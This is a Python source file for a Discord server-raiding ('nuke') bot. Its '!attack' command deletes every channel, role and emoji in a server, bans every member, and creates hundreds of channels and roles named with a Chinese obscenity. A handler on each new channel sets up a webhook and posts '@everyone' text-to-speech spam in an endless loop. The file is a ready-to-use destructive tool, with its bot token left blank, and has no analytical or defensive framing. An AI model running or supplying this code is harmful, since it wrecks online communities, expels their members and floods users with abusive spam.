import asyncio

import discord
from discord.ext import commands

# == config ==
command_prefix = "!"
command_name = "attack"

channel_name = "吃我雞巴"
role_name = "吃我雞巴"
webhook_name = "幹垃圾群組"
spam_msg = "@everyone @here\n吃我雞巴"

# ============

bot = commands.Bot(command_prefix=command_prefix, intents=discord.Intents.all(), help_command=None)
token = ""

@bot.event
async def on_ready():
    print(f"您的炸群機器人 {bot.user} 已準備")
    print(f"請使用 {command_prefix}{command_name} 進行轟炸")

async def delete_channel(ctx):
    for channel in ctx.guild.channels:
        try:
            await channel.delete()
        except:
            pass

async def delete_role(ctx):
    for role in ctx.guild.roles:
        try:
            await role.delete()
        except:
            pass

async def ban_member(ctx):
    for member in ctx.guild.members:
        try:
            await member.ban()
        except:
            pass

async def delete_emoji(ctx):
    for emoji in ctx.guild.emojis:
        try:
            await emoji.delete()
        except:
            pass

async def create_channels(ctx):
    try:
        channel = await ctx.guild.create_text_channel(name=channel_name)
    except:
        pass

    return channel

async def create_roles(ctx):
    try:
        role = await ctx.guild.create_role(name=role_name)
    except:
        pass

    return role

async def extra(ctx):
    task = [f(ctx) for _ in range(500) for f in (create_channels, create_roles)]
    await asyncio.sleep(0.5)
    await asyncio.gather(*task)

@bot.command(name=command_name)
async def attack(ctx):
    await asyncio.gather(
        delete_channel(ctx),
        delete_role(ctx),
        ban_member(ctx),
        delete_emoji(ctx),
        extra(ctx),
    )

@bot.event
async def on_guild_channel_create(channel):
    webhook = await channel.create_webhook(name=webhook_name)

    while True:
        await asyncio.gather(
            channel.send(spam_msg,tts=True),
            webhook.send(spam_msg,tts=True),
        )

bot.run(token)
